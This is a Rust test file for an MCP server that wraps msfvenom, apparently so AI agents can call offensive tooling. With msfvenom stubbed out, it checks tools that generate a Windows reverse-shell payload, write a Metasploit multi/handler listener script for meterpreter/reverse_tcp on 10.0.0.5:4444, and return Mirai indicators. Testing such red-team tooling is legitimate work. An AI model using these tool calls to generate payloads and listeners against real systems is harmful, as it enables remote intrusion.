#![cfg(feature = "mcp")]

use std::env;
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::PathBuf;

use rmcp::model::CallToolRequestParams;
use rmcp::ServiceExt;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use tempfile::TempDir;

struct Home {
    _dir: TempDir,
    path: PathBuf,
    bin: PathBuf,
}

fn home() -> Home {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().to_path_buf();
    fs::write(path.join("config.toml"), "system_paths = false\n").unwrap();
    let bin_dir = path.join("tools/msfvenom/bin");
    fs::create_dir_all(&bin_dir).unwrap();
    Home {
        _dir: dir,
        path,
        bin: bin_dir.join("msfvenom"),
    }
}

impl Home {
    fn stub(&self, body: &str) {
        fs::write(&self.bin, format!("#!/bin/sh\n{}\n", body)).unwrap();
        fs::set_permissions(&self.bin, fs::Permissions::from_mode(0o755)).unwrap();
    }
}

fn pe_blob(home: &Home) -> PathBuf {
    let mut data = vec![0u8; 0x40];
    data[..2].copy_from_slice(b"MZ");
    data[0x3c..0x40].copy_from_slice(&0x40u32.to_le_bytes());
    data.extend_from_slice(b"PE\0\0");
    let blob = home.path.join("blob.bin");
    fs::write(&blob, data).unwrap();
    blob
}

fn recording_stub(_home: &Home, blob: &std::path::Path) -> String {
    format!(
        r#"
if [ "$1" = "--version" ]; then echo "Framework Version: 6.4.0-dev"; exit 0; fi
out=""
while [ $# -gt 0 ]; do if [ "$1" = "-o" ]; then out="$2"; fi; shift; done
/bin/cp '{blob}' "$out"
echo "Payload size: 68 bytes"
"#,
        blob = blob.display()
    )
}

fn sha256(data: &[u8]) -> String {
    Sha256::digest(data)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

fn text_of(res: &rmcp::model::CallToolResult) -> String {
    res.content
        .iter()
        .map(|block| block.as_text().map(|t| t.text.clone()).unwrap_or_default())
        .collect::<Vec<_>>()
        .join("")
}

fn json_text(res: &rmcp::model::CallToolResult) -> Value {
    let text = text_of(res);
    serde_json::from_str(&text).unwrap_or_else(|_| panic!("tool did not return JSON text: {text}"))
}

#[tokio::test]
async fn mcp_tools_in_memory() {
    let home = home();
    env::set_var("THETUSTRAT_HOME", &home.path);
    let blob = pe_blob(&home);
    home.stub(&recording_stub(&home, &blob));

    let (client_io, server_io) = tokio::io::duplex(64 * 1024);
    let server_task = tokio::spawn(async move {
        let running = thetustrat::mcp::FatratMcpServer::new()
            .serve(server_io)
            .await
            .unwrap();
        running.waiting().await.unwrap();
    });

    let client = rmcp::service::serve_client((), client_io).await.unwrap();

    let tools = client.peer().list_tools(None).await.unwrap();
    assert_eq!(tools.tools.len(), 6);
    assert!(tools.tools.iter().any(|t| t.name == "iocs"));

    let res = client
        .peer()
        .call_tool(
            CallToolRequestParams::new("iocs")
                .with_arguments(json!({ "preset": "mirai" }).as_object().unwrap().clone()),
        )
        .await
        .unwrap();
    let value = json_text(&res);
    assert_eq!(value["table_key"], "0xDEADBEEF");
    assert_eq!(value["effective_xor_byte"], "0x22");

    let res = client
        .peer()
        .call_tool(CallToolRequestParams::new("list_payloads"))
        .await
        .unwrap();
    let routes = json_text(&res).as_array().unwrap().len();
    assert_eq!(routes, thetustrat::spec::RouteId::ALL.len());

    let args = json!({
        "route": "windows_x64_exe",
        "lhost": "10.0.0.5",
        "lport": 4444,
        "out": "mcp_test.exe"
    });
    let res = client
        .peer()
        .call_tool(
            CallToolRequestParams::new("generate_payload")
                .with_arguments(args.as_object().unwrap().clone()),
        )
        .await
        .unwrap();
    let value = json_text(&res);
    assert_eq!(
        value["artifact"]["sha256"],
        sha256(&fs::read(&blob).unwrap())
    );
    assert_eq!(value["artifact"]["kind"], "PE");

    let args = json!({
        "route": "windows_x64_exe",
        "lhost": "10.0.0.5",
        "lport": 4444,
        "name": "mcp_test"
    });
    let res = client
        .peer()
        .call_tool(
            CallToolRequestParams::new("create_listener")
                .with_arguments(args.as_object().unwrap().clone()),
        )
        .await
        .unwrap();
    let value = json_text(&res);
    let rc_path = home.path.join("output/listeners/mcp_test.rc");
    assert!(rc_path.exists(), "{}", value);
    let rc = fs::read_to_string(&rc_path).unwrap();
    assert!(rc.contains("use exploit/multi/handler"));
    assert!(rc.contains("set PAYLOAD windows/x64/meterpreter/reverse_tcp"));
    assert!(rc.contains("set LHOST 10.0.0.5"));
    assert!(rc.contains("set LPORT 4444"));

    let res = client
        .peer()
        .call_tool(CallToolRequestParams::new("doctor"))
        .await
        .unwrap();
    let value = json_text(&res);
    assert!(!value["tools"].as_array().unwrap().is_empty());

    let args = json!({"unknown": true});
    let res = client
        .peer()
        .call_tool(
            CallToolRequestParams::new("list_payloads")
                .with_arguments(args.as_object().unwrap().clone()),
        )
        .await;
    // rmcp reports bad parameters either as a protocol error or as an `is_error` result.
    let rejected = match res {
        Err(_) => true,
        Ok(result) => result.is_error == Some(true),
    };
    assert!(rejected, "unknown field should be rejected");

    client.cancel().await.unwrap();
    server_task.abort();
    env::remove_var("THETUSTRAT_HOME");
}
